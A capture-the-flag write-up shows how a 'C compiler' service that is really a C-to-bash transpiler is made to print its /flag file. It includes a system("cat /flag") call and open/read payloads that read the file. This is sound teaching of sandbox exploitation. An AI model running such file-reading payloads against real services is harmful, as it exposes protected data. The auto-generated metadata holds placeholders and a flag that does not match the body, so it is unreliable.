---
title: "GPN CTF 2026 — Misc: Finally a C compiler you can trust!"
contest: "GPN-CTF-2026"
year: "2026"
difficulty: "medium"
vuln_type: "web_rce"
attack_chain: "ncat --ssl boiled-anchovies-dusted-with-fermented-tapenade-sjsw.gpn24.ctf.kitctf.de 443 → Enter your C code on a single line."
key_payload: "CTF{li8c_GETS()_F4n5_Ke3p_on_wINninG!_I5n'T_IT_cOnvEn1Ent_th4t_REPLY_Is_N07_8l4CKListed?}"
one_liner: "GPN CTF 2026 — Misc: Finally a C compiler you can trust!"
lesson: "|"
quality: "medium"
full_path: "GPN-CTF-2026-GPN CTF 2026 — Misc_ Finally a C compiler you can trust!.full.md"
meta_path: "GPN-CTF-2026-GPN CTF 2026 — Misc_ Finally a C compiler you can trust!.meta.md"
images_removed: true
images_removed_count: 0
schema_version: "v3.1.0-GitHub-Import"
summary: "GPN CTF 2026 — Misc: Finally a C compiler you can trust!"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 9
images_count: 0
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/N4P1x/Writeups/blob/main/GPN-CTF-2026/misc/Paradise Nut.md"
wp_author: "N4P1x"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（N4P1x-Writeups）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: N4P1x-Writeups"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# GPN CTF 2026 — Misc: Finally a C compiler you can trust!

# GPN CTF 2026 — Misc: Finally a C compiler you can trust!

**Author:** N4P1  
**Date:** June 2026

---

## Challenge

> Finally a C compiler you can trust!

```
ncat --ssl boiled-anchovies-dusted-with-fermented-tapenade-sjsw.gpn24.ctf.kitctf.de 443
```

---

## 1. Initial Recon

Connecting to the server gives an interactive prompt:

```
Enter your C code on a single line.
>
```

The server accepts C code on one line, compiles it, and executes it immediately.

---

## 2. Understanding the "Compiler"

### putchar works

```
> int putchar(int);int main(){putchar(65);putchar(10);return 0;}
A
```

`putchar` outputs `A` — compilation and execution succeed.

### system() reveals the backend

```
> int system(const char*);int main(){system("cat /flag");return 0;}
/dev/fd/63: line 7: _system: command not found
```

**Key observations:**
- Error format `/dev/fd/63: line N` is a **bash** error — the code is converted to a shell script.
- Identifiers get prefixed with `_` (`system` → `_system`).
- This is a **C-to-bash transpiler** with a shell backend.

---

## 3. Exploitation — Reading the Flag

### Attempt 1: fopen / fgetc

```c
int putchar(int);int main(){
  FILE*f=fopen("/flag","r");
  if(f){int c;while((c=fgetc(f))!=-1)putchar(c);fclose(f);}
  return 0;
}
```

**Result:** `/dev/fd/63: line 10: _FILE: unbound variable`

`FILE*` → `_FILE` (undefined bash variable). Type names are also prefixed with `_`.

### Attempt 2: open / read with local array

```c
int putchar(int);int open(const char*,int);int read(int,void*,int);int close(int);
int main(){
  int f=open("/flag",0);
  if(f>=0){
    char b[256];
    int n=read(f,b,255); b[n]=0;
    int i=0; while(b[i]) putchar(b[i++]);
    close(f);
  }
  return 0;
}
```

**Result:** `local array/struct value type is not supported for shell backend. Use a reference type instead.`

Local arrays are not supported by the shell backend.

### Attempt 3: Global array — works!

Moving the buffer to **global scope** fixes the issue.

```c
int putchar(int);
int open(const char*,int);
int read(int,void*,int);
int close(int);

char b[256];

int main(){
  int f=open("/flag",0);
  if(f>=0){
    int n=read(f,b,255); b[n]=0;
    int i=0; while(b[i]) putchar(b[i++]);
    close(f);
  }
  return 0;
}
```

**One-liner version:**

```
int putchar(int);int open(const char*,int);int read(int,void*,int);int close(int);char b[256];int main(){int f=open("/flag",0);if(f>=0){int n=read(f,b,255);b[n]=0;int i=0;while(b[i])putchar(b[i++]);close(f);}return 0;}
```

---

## 4. Flag

```
GPNCTF{li8c_GETS()_F4n5_Ke3p_on_wINninG!_I5n'T_IT_cOnvEn1Ent_th4t_REPLY_Is_N07_8l4CKListed?}
```

---

## 5. Summary

| Approach                              | Result                              |
| ------------------------------------- | ----------------------------------- |
| `fopen` / `fgetc`                     | `FILE` → `_FILE` (unbound variable) |
| `open` / `read` with **local** array  | Shell backend rejects local arrays  |
| `open` / `read` with **global** array | Flag retrieved                      |

The "C compiler" is a **C-to-bash transpiler** that:
- Prefixes all identifiers with `_` in the generated shell script.
- Supports POSIX functions when declared with prototypes.
- Does not support local stack arrays — use global arrays instead.
- Executes the shell script via `/dev/fd/63`.